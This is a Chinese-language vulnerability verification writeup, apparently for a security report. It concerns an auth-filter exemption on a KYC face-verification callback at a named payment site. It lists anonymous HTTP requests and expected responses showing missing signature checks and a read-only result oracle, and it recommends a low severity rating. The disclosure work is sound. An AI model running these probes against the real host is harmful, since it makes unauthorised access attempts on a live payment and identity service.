# app.xpayb.com KYC 人脸认证回调：精确路径豁免全局 401 鉴权过滤器

## 一、结论（先看这段，避免越级定级）
- `/api/v1/**` 整体由全局会话鉴权过滤器兜底：任何未带会话的请求一律
  `401` + 58B `{"message":"登录已过期，请重新登录","ok":false}`，连未映射路径也一样。
- `/api/v1/kyc/face/callback` 是该过滤器白名单里的**精确路径**（不带尾斜杠、不覆盖
  `/api/v1/kyc/**`），因此匿名 GET 可直达 KYC 实人认证回调处理器。
- 处理器行为：只支持 `GET/HEAD/OPTIONS`；不校验 `sign/timestamp/nonce`；
  忽略客户端传入的 `passed/result/state`；按 `certifyId` 自行查库返回
  `200` + 27B `{"ok":false,"passed":false}`。
- 因此成立的是「匿名可达 + 认证结果布尔预言机」，**不成立**「伪造实名通过」
  「认证状态写入」——后者需要写处理器或服务端采信客户端参数，本次均未观测到。

## 二、前置条件
1. 目标 443 可达（可经 CDN/反代）。
2. 零凭据：不需要 Cookie / Authorization / Bearer / 签名 / 验证码。
3. 执行机若有系统代理或记录代理，**必须** `curl --noproxy '*'` 直连；
   否则响应被代理改写会产生假 200 / 假 JSON。
4. 探测只用**不存在的** certifyId / bizNo（如 `ZZNOTEXIST21545`），
   不触碰真实订单与实名数据；串行、start-to-start ≥2s。

## 三、请求与期望响应（逐条照打）

### 0) 基线：确认全局鉴权确实存在
```http
GET /api/v1/zzznotexist21545 HTTP/2
Host: <HOST>
User-Agent: <桌面 UA>
```
```
HTTP/2 401
content-length: 58
{"message":"登录已过期，请重新登录","ok":false}
```

### 1) 路由标定：真实映射 vs 未映射兜底
```http
OPTIONS /api/v1/kyc/face/callback HTTP/2
Host: <HOST>
```
```
HTTP/2 200
allow: GET,HEAD,OPTIONS
content-length: 0
```
判据：真实映射路由的 OPTIONS 返回 200 + Allow 头；未映射路径通常是 500。
这一步是整条链的**分叉点**，不做容易把「兜底」误判成「豁免」。

### 2) 匿名业务响应：穿过过滤器到达处理器
```http
GET /api/v1/kyc/face/callback?certifyId=ZZNOTEXIST21545 HTTP/2
Host: <HOST>
```
```
HTTP/2 200
content-length: 27
{"ok":false,"passed":false}
```

### 3) 无签名差分
```http
GET /api/v1/kyc/face/callback?bizNo=ZZNOTEXIST21545&certifyId=ZZ1&sign=bogussign&timestamp=1700000000&nonce=x HTTP/2
Host: <HOST>
```
```
HTTP/2 200
content-length: 27
{"ok":false,"passed":false}
```
与步骤 2 逐字节一致 → 回调**未校验签名**，无 sign/timestamp/nonce 强制字段。

### 4) 客户端参数不信任差分
```http
GET /api/v1/kyc/face/callback?certifyId=ZZ1&passed=true&result=true&state=SUCCESS HTTP/2
Host: <HOST>
```
```
HTTP/2 200
content-length: 27
{"ok":false,"passed":false}
```
→ 服务端按 certifyId 自行查询，客户端 passed/result 被忽略，
**不能**凭参数伪造实名通过。

### 5) 无匿名写入口（决定定级上限）
```http
POST /api/v1/kyc/face/callback?certifyId=ZZ1 HTTP/2
Host: <HOST>
Content-Type: application/json
Content-Length: 0
```
```
HTTP/2 500
content-length: 125
{"errorId":"<uuid>","message":"服务器暂时无法处理请求，请稍后重试","ok":false}
```
结合步骤 1 的 `Allow: GET,HEAD,OPTIONS` → 无 POST 处理器，不存在匿名可写回调。

### 6) 豁免粒度：精确路径而非前缀
```http
GET /api/v1/kyc/zzznotexist21545 HTTP/2      -> 401 / 58B
GET /api/v1/kyc/face/callback/ HTTP/2        -> 401 / 58B   （尾斜杠不豁免）
```
→ 影响范围局限于单条回调路由，不是整个 `/api/v1/kyc/**`。

### 7) 同产品 vhost 同构（可选交叉验证）
```
GET https://pay.<域>/api/v1/kyc/face/callback?certifyId=ZZ1  -> 200 / 27B，响应体相同
```

## 四、判据汇总（缺一不成立 / 缺一就不能升定级）
| 观测 | 结论 |
|---|---|
| 基线 401/58B | /api/v1/** 有全局鉴权 |
| OPTIONS 200 + Allow | 真实映射路由 |
| 匿名 GET 200/27B | 回调被豁免，匿名可达 |
| 有/无签名响应逐字节相同 | 无签名校验 |
| 加 passed/result 响应不变 | 不采信客户端结果 → 不能伪造通过 |
| POST 500 + Allow 无 POST | 无匿名写入口 → 只能是读预言机 |
| 前缀路径/尾斜杠仍 401 | 豁免精确到单条路径 → 影响面有限 |

## 五、失败时的常见原因
1. **拿到 200 但是 HTML/代理页**：执行机挂了代理，未加 `--noproxy '*'`；
   要看 `content-type` 与字节数，不能只看状态码。
2. **OPTIONS 返回 500**：该路径未被映射，或 WAF/网关先拦了；换方法或先确认前缀路由。
3. **401 且 body 不是 58B**：可能是另一层网关（CDN/WAF）在更前面拦住，需要确认出口 IP 是否被封。
4. **误报「可伪造实名通过」**：只做了参数注入、没做「与不加参数逐字节对比」；
   必须证明服务端确实采信客户端字段，否则只能定 low。
5. **触发风控**：用真实 certifyId 探测；应全程只用随机假 ID。

## 六、定级与写法建议
- 定性：未授权访问 / 认证回调缺乏鉴权与签名校验（Vertical privilege boundary / BFLA 的子类）。
- 严重度：low（本次实测面），因为仅读、参数不信任、无写入口。
- 报告口径示例：「`/api/v1/kyc/face/callback` 被全局 401 过滤器以精确路径豁免，
  任何未认证方均可调用 KYC 实人认证回调并按 certifyId 查询认证结果，
  构成认证状态预言机；回调同时缺少签名校验，属纵深防御缺失。」
- 若要升级：需继续验证是否存在 POST/写处理器、或 certifyId 可枚举真实记录并回吐 PII。